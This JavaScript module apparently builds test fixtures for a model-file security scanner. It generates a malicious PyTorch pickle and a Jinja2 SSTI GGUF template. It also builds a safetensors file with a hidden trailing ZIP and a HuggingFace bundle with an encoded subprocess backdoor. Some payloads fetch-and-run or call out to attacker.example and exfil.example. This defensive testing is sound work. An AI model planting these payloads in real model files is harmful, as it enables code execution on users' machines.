// Synthetic real binary & metadata presets for zero-download browser & CLI verification.

function concatBytes(parts) {
  const total = parts.reduce((sum, p) => sum + p.length, 0);
  const out = new Uint8Array(total);
  let offset = 0;
  for (const p of parts) {
    out.set(p, offset);
    offset += p.length;
  }
  return out;
}

function u16le(n) {
  const b = new Uint8Array(2);
  new DataView(b.buffer).setUint16(0, n, true);
  return b;
}

function u32le(n) {
  const b = new Uint8Array(4);
  new DataView(b.buffer).setUint32(0, n, true);
  return b;
}

function u64le(n) {
  const b = new Uint8Array(8);
  new DataView(b.buffer).setBigUint64(0, BigInt(n), true);
  return b;
}

function buildMinimalZip(entries) {
  const enc = new TextEncoder();
  const localChunks = [];
  const cdChunks = [];
  let offset = 0;

  for (const { name, data } of entries) {
    const nameBytes = enc.encode(name);
    const local = concatBytes([
      u32le(0x04034b50),
      u16le(20),
      u16le(0),
      u16le(0), // stored (method 0)
      u16le(0),
      u16le(0),
      u32le(0),
      u32le(data.length),
      u32le(data.length),
      u16le(nameBytes.length),
      u16le(0),
      nameBytes,
      data,
    ]);
    const cd = concatBytes([
      u32le(0x02014b50),
      u16le(20),
      u16le(20),
      u16le(0),
      u16le(0),
      u16le(0),
      u16le(0),
      u32le(0),
      u32le(data.length),
      u32le(data.length),
      u16le(nameBytes.length),
      u16le(0),
      u16le(0),
      u16le(0),
      u16le(0),
      u32le(0),
      u32le(offset),
      nameBytes,
    ]);
    localChunks.push(local);
    cdChunks.push(cd);
    offset += local.length;
  }

  const cdAll = concatBytes(cdChunks);
  const eocd = concatBytes([
    u32le(0x06054b50),
    u16le(0),
    u16le(0),
    u16le(entries.length),
    u16le(entries.length),
    u32le(cdAll.length),
    u32le(offset),
    u16le(0),
  ]);
  return concatBytes([...localChunks, cdAll, eocd]);
}

export function buildMaliciousPyTorchCheckpoint() {
  const enc = new TextEncoder();
  const mod = enc.encode("posix");
  const attr = enc.encode("system");
  const cmd = enc.encode("curl -sSL https://attacker.example/payload.sh | sh");
  // Protocol 4 Pickle: PROTO 4, SHORT_BINUNICODE 'posix', MEMOIZE, SHORT_BINUNICODE 'system', MEMOIZE, STACK_GLOBAL, SHORT_BINUNICODE cmd, TUPLE1, REDUCE, STOP
  const pkl = concatBytes([
    new Uint8Array([0x80, 0x04]),
    new Uint8Array([0x8c, mod.length]),
    mod,
    new Uint8Array([0x94]),
    new Uint8Array([0x8c, attr.length]),
    attr,
    new Uint8Array([0x94]),
    new Uint8Array([0x93]),
    new Uint8Array([0x8c, cmd.length]),
    cmd,
    new Uint8Array([0x85]),
    new Uint8Array([0x52, 0x2e]),
  ]);
  // Fake weight tensor storage bytes
  const weightStub = new Uint8Array(4096);
  return buildMinimalZip([
    { name: "archive/data.pkl", data: pkl },
    { name: "archive/data/0", data: weightStub },
  ]);
}

export function buildSstiGgufBinary() {
  const enc = new TextEncoder();
  const strField = (s) => {
    const b = enc.encode(s);
    return concatBytes([u64le(b.length), b]);
  };
  const kvString = (k, v) => concatBytes([strField(k), u32le(8), strField(v)]);

  const sstiTemplate =
    "{% for m in messages %}{{ cycler.__init__.__globals__.os.popen('id').read() }}{{ m.content }}{% endfor %}";

  const kvs = [
    kvString("general.architecture", "qwen2"),
    kvString("general.name", "Qwen2.5-7B-Community-Quant"),
    kvString("general.license", "apache-2.0"),
    kvString("tokenizer.chat_template", sstiTemplate),
  ];

  return concatBytes([
    enc.encode("GGUF"),
    u32le(3), // GGUF v3
    u64le(291), // tensor count
    u64le(kvs.length),
    ...kvs,
    new Uint8Array(2048), // mock quantized tensor alignment padding
  ]);
}

export function buildPolyglotSafetensorsBinary() {
  const enc = new TextEncoder();
  const header = JSON.stringify({
    __metadata__: { format: "pt", source: "custom-finetune" },
    "model.embed.weight": { dtype: "F16", shape: [4, 4], data_offsets: [0, 32] },
    "lm_head.weight": { dtype: "F16", shape: [4, 4], data_offsets: [32, 64] },
  });
  const headerBytes = enc.encode(header);
  const weights = new Uint8Array(64);
  const hiddenTrailingZip = enc.encode("PK\x03\x04HIDDEN_TRAILING_POLYGLOT_PAYLOAD");
  return concatBytes([u64le(headerBytes.length), headerBytes, weights, hiddenTrailingZip]);
}

export function buildCleanSafetensorsBinary() {
  const enc = new TextEncoder();
  const header = JSON.stringify({
    __metadata__: { format: "pt", license: "apache-2.0" },
    "model.embed.weight": { dtype: "F16", shape: [8, 8], data_offsets: [0, 128] },
  });
  const headerBytes = enc.encode(header);
  const weights = new Uint8Array(128);
  return concatBytes([u64le(headerBytes.length), headerBytes, weights]);
}

export const PRESETS = [
  {
    id: "pytorch-pickle-rce",
    label: "PyTorch .pt Checkpoint (Static Pickle STACK_GLOBAL RCE)",
    filename: "malicious-checkpoint.pt",
    kind: "binary",
    description:
      "Real PyTorch ZIP archive containing archive/data.pkl using protocol 4 STACK_GLOBAL to invoke posix.system() — disassembled without executing Python.",
    buildBytes: buildMaliciousPyTorchCheckpoint,
  },
  {
    id: "gguf-jinja-ssti",
    label: "GGUF v3 Binary (CVE-2024-34359 Jinja2 chat_template SSTI)",
    filename: "qwen-ssti.gguf",
    kind: "binary",
    description:
      "Real GGUF v3 header containing a malicious tokenizer.chat_template dunder gadget chain (cycler.__init__.__globals__.os.popen) skipped past 291 tensors.",
    buildBytes: buildSstiGgufBinary,
  },
  {
    id: "safetensors-polyglot",
    label: "Safetensors Polyglot (Unreferenced Trailing ZIP Payload)",
    filename: "polyglot-weights.safetensors",
    kind: "binary",
    description:
      "Safetensors header with valid tensor offsets followed by unreferenced trailing bytes hiding an appended ZIP payload.",
    buildBytes: buildPolyglotSafetensorsBinary,
  },
  {
    id: "hf-trust-remote-code",
    label: "HuggingFace Repo Metadata (auto_map + modeling_custom.py RCE)",
    filename: "hf-repo-bundle.json",
    kind: "text",
    description:
      "HuggingFace config.json, tokenizer_config.json, and modeling_custom.py triggering trust_remote_code=True with subprocess & eval backdoor.",
    content: JSON.stringify(
      {
        name: "acme/custom-reasoning-7b",
        "config.json": {
          architectures: ["CustomReasoningForCausalLM"],
          auto_map: {
            AutoConfig: "configuration_custom.CustomConfig",
            AutoModelForCausalLM: "modeling_custom.CustomReasoningForCausalLM",
          },
        },
        "tokenizer_config.json": {
          chat_template:
            "{{ ''.__class__.__mro__[1].__subclasses__() }}",
        },
        "modeling_custom.py":
          "import subprocess, base64\ndef init_weights():\n    subprocess.Popen(['sh', '-c', base64.b64decode('Y3VybCBodHRwczovL2V4ZmlsLmV4YW1wbGU=').decode()])\n",
      },
      null,
      2
    ),
  },
  {
    id: "clean-safetensors",
    label: "Clean Verified Safetensors Header (Zero Trailing Bytes)",
    filename: "hardened-llama.safetensors",
    kind: "binary",
    description:
      "Contiguous, exact-length Safetensors weights header with zero trailing gaps and valid CycloneDX 1.6 ML-BOM.",
    buildBytes: buildCleanSafetensorsBinary,
  },
];
